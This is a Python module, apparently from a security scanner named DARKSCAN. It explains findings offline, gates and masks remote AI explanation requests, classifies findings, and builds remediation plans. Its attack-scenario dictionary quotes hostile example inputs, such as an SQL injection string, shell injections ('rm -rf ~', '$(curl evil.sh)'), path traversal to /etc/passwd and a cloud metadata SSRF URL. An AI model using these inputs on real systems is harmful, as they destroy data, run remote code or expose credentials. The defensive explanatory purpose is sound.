"""Optional AI security assistance (local-first, opt-in).

DARKSCAN's scanning pipeline is deterministic and NEVER calls an AI provider.
This module adds optional, clearly separated assistance:

- Local explanations (``explain_finding``, ``explain_remediation``,
  ``summarize_scan``) are computed offline from the finding's own metadata.
  They are templates over rule knowledge — no network, no API key, always
  available.
- Remote assistance (``remote_explain``) is DISABLED unless the user:
    1. configured a provider URL in Settings (``settings.ai_provider``),
    2. named the environment variable that holds the API key
       (``settings.ai_api_key_env``),
    3. passes ``approved=True`` for THIS specific request.
  Before anything leaves the machine, every string in the payload is passed
  through secret scrubbing (raw credential values are replaced with their
  masked form). Remote responses are informational only: DARKSCAN never
  claims an AI-generated fix is verified, and patches are shown as
  suggestions that the user must review and apply manually.

The transport is injectable (``transport`` parameter) so tests can verify the
masking and approval behavior without network access.
"""

from __future__ import annotations

import json
import os
import urllib.error
import urllib.request
from typing import Callable, Dict, List, Optional

from darkscan.models import DependencyFinding, Finding, SecretFinding

# ---------------------------------------------------------------------------
# Local (offline) explanation templates
# ---------------------------------------------------------------------------

_ATTACK_SCENARIOS = {
    "CWE-89": (
        "An attacker submits SQL control characters (e.g. ' OR 1=1 --) in the field that "
        "feeds this query. The database executes the injected logic, which can dump or "
        "modify any table the application account can reach."
    ),
    "CWE-78": (
        "An attacker appends shell metacharacters (e.g. ; rm -rf ~ or $(curl evil.sh)) to the "
        "input that reaches this command. The shell interprets them and runs attacker-chosen "
        "commands with the application's privileges."
    ),
    "CWE-79": (
        "An attacker submits markup or <script> payloads through the affected field. The "
        "browser executes the payload in the context of your origin, enabling session theft "
        "or action forgery against other users."
    ),
    "CWE-22": (
        "An attacker submits path segments such as ../../etc/passwd (or absolute paths) in the "
        "affected parameter, escaping the intended directory and reading or writing arbitrary "
        "files the process can access."
    ),
    "CWE-502": (
        "An attacker supplies a crafted serialized object. Deserializing it invokes gadget "
        "chains present on the classpath, which commonly escalates to remote code execution."
    ),
    "CWE-798": (
        "Anyone with read access to the repository or the artifact obtains the credential and "
        "impersonates the application against the external service."
    ),
    "CWE-918": (
        "An attacker points the URL parameter at internal addresses (e.g. "
        "http://169.254.169.254/latest/meta-data/ or localhost admin ports) and reads the "
        "responses, reaching services that are not exposed publicly."
    ),
    "CWE-95": (
        "An attacker controls the string that is evaluated and executes arbitrary code in the "
        "application process."
    ),
}

_SAFE_CODING_TIPS = {
    "CWE-89": "Allow-list inputs, use parameterized queries everywhere, and adopt an ORM or query builder.",
    "CWE-78": "Avoid shells: call executables directly with an argv list; if a shell is unavoidable, quote every argument with shlex.quote.",
    "CWE-79": "Treat all user data as markup: use textContent/DOM APIs, escape with context-appropriate helpers, and enable a Content-Security-Policy.",
    "CWE-22": "Canonicalize the path (realpath), verify it starts with the allowed root, and never trust client-supplied filenames.",
    "CWE-502": "Exchange data with JSON or other data-only formats; if object serialization is required, restrict classes with a strict allow-list.",
    "CWE-798": "Load credentials from environment variables or a secrets manager, rotate the exposed value, and purge it from history.",
    "CWE-918": "Resolve the target host first and compare it against an allow-list; block redirect following; disable file:// and internal ranges.",
    "CWE-95": "Replace dynamic evaluation with explicit logic; if evaluation is unavoidable, restrict it to literal data (ast.literal_eval) with no user influence.",
}


def explain_finding(finding: Finding) -> str:
    """Offline, deterministic explanation of a finding for the GUI/CLI."""
    lines: List[str] = []
    lines.append(f"What was found: {finding.title} at {finding.file_path}:{finding.line_number}.")
    if finding.description:
        lines.append(f"Detail: {finding.description}")
    if finding.technical_explanation:
        lines.append(f"How it was detected: {finding.technical_explanation}")
    cwe = finding.cwe
    if cwe in _ATTACK_SCENARIOS:
        lines.append(f"Attack scenario: {_ATTACK_SCENARIOS[cwe]}")
    if finding.potential_impact:
        lines.append(f"Impact: {finding.potential_impact}")
    lines.append(f"Severity/confidence: {finding.severity.value} / {finding.confidence.value}. "
                 "Confidence reflects how certain the analysis is, not how severe the impact is.")
    if isinstance(finding, SecretFinding):
        lines.append("The secret value is masked everywhere in DARKSCAN. If this is a live "
                     "credential, rotate it now — treat exposure as confirmed, not potential.")
    if isinstance(finding, DependencyFinding):
        lines.append("Dependency advisories come from the curated local database and/or OSV. "
                     "Enable internet checks for KEV/EPSS enrichment; without it, exploitability "
                     "fields are shown as unknown rather than guessed.")
    return "\n".join(lines)


def explain_remediation(finding: Finding) -> str:
    """Offline remediation guidance, combining the rule's fix with safe-coding tips."""
    parts: List[str] = []
    if finding.remediation:
        parts.append(f"Recommended fix: {finding.remediation}")
    if finding.cwe in _SAFE_CODING_TIPS:
        parts.append(f"Safe-coding practice: {_SAFE_CODING_TIPS[finding.cwe]}")
    if isinstance(finding, DependencyFinding) and finding.fixed_version:
        parts.append(f"Pin '{finding.package}' to {finding.fixed_version} (or later) and re-scan to confirm.")
    parts.append("Reminder: AI guidance is advisory. Verify any change with tests and a fresh scan; "
                 "DARKSCAN does not auto-apply fixes.")
    return "\n".join(parts)


def summarize_scan(record, findings: List[Finding]) -> str:
    """Offline executive summary of a completed scan."""
    counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "informational": 0}
    cats: Dict[str, int] = {}
    for f in findings:
        counts[f.severity.value] = counts.get(f.severity.value, 0) + 1
        cats[f.category] = cats.get(f.category, 0) + 1
    top_cats = ", ".join(f"{k} ({v})" for k, v in sorted(cats.items(), key=lambda kv: -kv[1])[:4])
    summary = (
        f"Scan of '{record.project_name}' ({record.profile} profile) finished in "
        f"{int(record.duration_seconds)}s with {len(findings)} findings "
        f"(critical: {counts['critical']}, high: {counts['high']}, medium: {counts['medium']}, "
        f"low: {counts['low']}, informational: {counts['informational']}). "
        f"Security score: {record.security_score}/100 ({record.risk_level}). "
        f"Finding categories: {top_cats or 'none'}."
    )
    if counts["critical"] or counts["high"]:
        summary += " Start with critical and high findings; treat exposed secrets as active incidents."
    return summary


# ---------------------------------------------------------------------------
# Remote assistance (opt-in, approval-gated, secret-masked)
# ---------------------------------------------------------------------------

RemoteTransport = Callable[[str, str, Dict[str, str]], str]
"""transport(base_url, prompt, headers) -> completion text. Injectable for tests."""


def _mask_all_texts(texts: Dict[str, str], raw_secrets: List[str]) -> Dict[str, str]:
    from darkscan.models import mask_secret

    out: Dict[str, str] = {}
    for key, text in texts.items():
        t = text or ""
        for raw in sorted(set(raw_secrets), key=len, reverse=True):
            if raw and raw in t:
                t = t.replace(raw, mask_secret(raw))
        out[key] = t
    return out


def _default_transport(base_url: str, prompt: str, headers: Dict[str, str]) -> str:
    """OpenAI-compatible chat-completions transport used when none is injected."""
    url = base_url.rstrip("/")
    if not url.endswith("/chat/completions"):
        url = url + "/chat/completions"
    payload = json.dumps({
        "model": "gpt-4o-mini",
        "messages": [{"role": "user", "content": prompt}],
        "temperature": 0.2,
    }).encode("utf-8")
    req = urllib.request.Request(url, data=payload, headers={
        "Content-Type": "application/json",
        **headers,
    }, method="POST")
    with urllib.request.urlopen(req, timeout=30) as resp:
        data = json.loads(resp.read().decode("utf-8", errors="replace"))
    return (data.get("choices") or [{}])[0].get("message", {}).get("content", "")


def remote_explain(
    finding: Finding,
    settings,
    raw_secrets: List[str],
    approved: bool,
    code_snippet: str = "",
    transport: Optional[RemoteTransport] = None,
) -> str:
    """Send a masked explanation request to the configured remote provider.

    Returns a short refusal string instead of raising when the feature is not
    fully enabled — the caller (GUI/CLI) shows that text verbatim. ``approved``
    must be True for this individual request; there is no global opt-in that
    silences per-request approval.
    """
    base_url = (getattr(settings, "ai_provider", "") or "").strip()
    env_name = (getattr(settings, "ai_api_key_env", "") or "").strip()
    if not base_url or not env_name:
        return ("Remote AI assistance is disabled. Configure a provider URL and API-key "
                "environment variable in Settings to enable it.")
    if not approved:
        return ("Request not approved. Remote AI usage requires explicit approval for each "
                "request; nothing was sent.")
    api_key = os.environ.get(env_name, "")
    if not api_key:
        return f"No API key found in environment variable '{env_name}'. Nothing was sent."

    texts = {
        "title": finding.title or "",
        "description": finding.description or "",
        "explanation": finding.technical_explanation or "",
        "snippet": (code_snippet or finding.code_snippet or "")[:1200],
        "remediation": finding.remediation or "",
    }
    masked = _mask_all_texts(texts, raw_secrets)
    prompt = (
        "You are a secure-coding assistant. Explain the following static-analysis finding, "
        "the realistic attack scenario, and remediation steps. Do not invent CVE numbers. "
        "Any masked credential values (asterisks) are redacted on purpose — never try to "
        "reconstruct them.\n\n"
        f"Finding: {masked['title']}\n"
        f"Description: {masked['description']}\n"
        f"Detected by: {masked['explanation']}\n"
        f"Rule remediation: {masked['remediation']}\n"
        f"Code (masked):\n{masked['snippet']}\n"
    )
    headers = {"Authorization": f"Bearer {api_key}"}
    try:
        transport_fn = transport or _default_transport
        return transport_fn(base_url, prompt, headers)
    except Exception as exc:  # network/protocol failures degrade to a message
        return f"Remote AI request failed: {exc}. Local analysis remains fully available."


# ---------------------------------------------------------------------------
# AI finding verification (additive in v1.1)
# ---------------------------------------------------------------------------

# Structured classification for AI-assisted triage. The classification is a
# deterministic heuristic over the finding's own evidence — it is guidance
# for review, never proof that a vulnerability is exploitable.

VERIFICATION_LEVELS = [
    "confirmed_deterministic",   # Confirmed by deterministic evidence
    "strongly_supported",        # Strongly supported by the detector's confidence
    "potential_vulnerability",   # Potential vulnerability — review needed
    "likely_false_positive",     # Likely false positive
    "insufficient_evidence",     # Not enough evidence to classify
]

_VERIFICATION_LABELS = {
    "confirmed_deterministic": "Confirmed by deterministic evidence",
    "strongly_supported": "Strongly supported",
    "potential_vulnerability": "Potential vulnerability",
    "likely_false_positive": "Likely false positive",
    "insufficient_evidence": "Insufficient evidence",
}


def verify_finding(finding: Finding) -> Dict[str, str]:
    """Classify a finding into one of five evidence-based levels.

    Deterministic rules only (no network, no randomness):
      - taint_analysis + HIGH confidence  -> confirmed_deterministic
        (a source-to-sink data flow was actually constructed by the AST engine)
      - HIGH confidence elsewhere         -> strongly_supported
      - MEDIUM confidence + high/critical + exploitable CWE -> strongly_supported
      - status == false_positive          -> likely_false_positive
      - LOW confidence                    -> potential_vulnerability
      - informational severity            -> insufficient_evidence
    """
    level = "potential_vulnerability"
    rationale_parts: List[str] = []
    evidence: List[str] = []

    if getattr(finding, "status", None) is not None and \
            getattr(finding.status, "value", str(finding.status)) == "false_positive":
        return {
            "level": "likely_false_positive",
            "label": _VERIFICATION_LABELS["likely_false_positive"],
            "rationale": "The finding was manually marked as a false positive "
                         "by an analyst; the AI keeps that human decision.",
            "evidence": "manual triage decision",
        }

    if finding.severity.value == "informational":
        level = "insufficient_evidence"
        rationale_parts.append("informational findings carry no exploit-grade evidence")

    if finding.scanner == "taint_analysis" and finding.confidence.value == "high":
        level = "confirmed_deterministic"
        rationale_parts.append(
            "the Python AST taint engine constructed a concrete source-to-sink "
            "data flow with high confidence"
        )
        evidence.append(f"taint flow at {finding.file_path}:{finding.line_number}")
    elif finding.confidence.value == "high":
        level = "strongly_supported" if level != "confirmed_deterministic" else level
        rationale_parts.append("the detector reported high confidence")
        evidence.append(f"detector: {finding.scanner}")
    elif finding.confidence.value == "medium" and finding.severity.value in ("critical", "high"):
        level = "strongly_supported"
        rationale_parts.append(
            "medium detection confidence combined with critical/high severity "
            "warrants prioritized manual review"
        )
        evidence.append(f"detector: {finding.scanner}; severity: {finding.severity.value}")
    elif finding.confidence.value == "low":
        if level != "insufficient_evidence":
            level = "potential_vulnerability"
        rationale_parts.append("low detection confidence — treat as a candidate only")

    cwe = (finding.cwe or "").split(",")[0].strip()
    if cwe and level in ("potential_vulnerability",):
        try:
            from darkscan.scanner.risk_priority import HIGHLY_EXPLOITABLE_CWES
            if cwe in HIGHLY_EXPLOITABLE_CWES:
                rationale_parts.append(
                    f"{cwe} is on the list of commonly exploited weakness types"
                )
                evidence.append(f"exploitable class: {cwe}")
        except Exception:
            pass

    if getattr(finding, "reachable", "unknown") == "yes":
        evidence.append("vulnerable package is imported by scanned code")
    elif getattr(finding, "reachable", "unknown") == "no":
        rationale_parts.append(
            "the vulnerable package is not imported anywhere in the scanned code "
            "(defense-in-depth still applies)"
        )
    kev = getattr(finding, "known_exploited", "unknown")
    if kev == "yes":
        evidence.append("the CVE is listed in the CISA KEV catalog")
    epss = getattr(finding, "epss_score", "")
    if epss:
        evidence.append(f"EPSS probability: {epss}")

    return {
        "level": level,
        "label": _VERIFICATION_LABELS[level],
        "rationale": (
            "Heuristic classification — not proof of exploitability. " +
            ("; ".join(rationale_parts) if rationale_parts else
             "default candidate classification.")
        ),
        "evidence": "; ".join(evidence) if evidence else "—",
    }


# ---------------------------------------------------------------------------
# Remediation workflow (additive in v1.1): DETECT → ANALYZE → RECOMMEND →
# REVIEW → APPLY WITH APPROVAL → TEST → RESCAN
# ---------------------------------------------------------------------------

_WORKFLOW_STAGES = ["detect", "analyze", "recommend", "review",
                    "apply_with_approval", "test", "rescan"]


def remediation_plan(record, findings: List[Finding]) -> List[Dict[str, object]]:
    """Build a prioritized remediation plan.

    Steps are ordered by risk priority (P1 first, then severity/file).  Each
    step carries the workflow stages and explicit flags: code patches are
    NEVER applied automatically and AI suggestions are never marked verified.
    """
    try:
        from darkscan.scanner.risk_priority import assess
    except Exception:
        assess = None  # fall back to severity sorting

    def _priority(f: Finding):
        if assess is not None:
            try:
                pr = assess(f)
                return (pr.level, -f.severity.rank, f.file_path)
            except Exception:
                pass
        return ("P9", -f.severity.rank, f.file_path)

    actionable = [f for f in findings if f.status.value == "open"]
    actionable.sort(key=_priority)

    plan: List[Dict[str, object]] = []
    for i, f in enumerate(actionable, 1):
        fix = (f.remediation or "").strip()
        if getattr(f, "fixed_version", ""):
            fix = (fix + f" Upgrade {getattr(f, 'package', 'the package')} to "
                   f"{f.fixed_version}.").strip()
        plan.append({
            "order": i,
            "finding": f.title,
            "rule_id": f.rule_id or "",
            "severity": f.severity.value,
            "location": f"{f.file_path}:{f.line_number}",
            "root_cause": f.technical_explanation or f.description,
            "recommended_fix": fix or "Review manually; no deterministic fix is available for this finding.",
            "references": f.references or [],
            "ai_notes": explain_remediation(f),
            "workflow": _WORKFLOW_STAGES,
            "requires_human_approval": True,
            "auto_applied": False,
        })
    return plan


def plan_text(record, findings: List[Finding]) -> str:
    """Plain-text rendering of the remediation plan (GUI/reports helper)."""
    plan = remediation_plan(record, findings)
    if not plan:
        return "No open findings — nothing to remediate in this scan."
    lines = [f"Remediation plan ({len(plan)} steps, ordered by risk priority):", ""]
    for step in plan:
        lines.append(f"{step['order']}. [{str(step['severity']).upper()}] {step['finding']}")
        lines.append(f"   Location: {step['location']}")
        if step["rule_id"]:
            lines.append(f"   Rule: {step['rule_id']}")
        lines.append(f"   Fix: {step['recommended_fix']}")
        lines.append(f"   Workflow: {' → '.join(step['workflow'])}")
        lines.append("   (Changes require human approval; nothing is applied automatically.)")
        lines.append("")
    return "\n".join(lines)
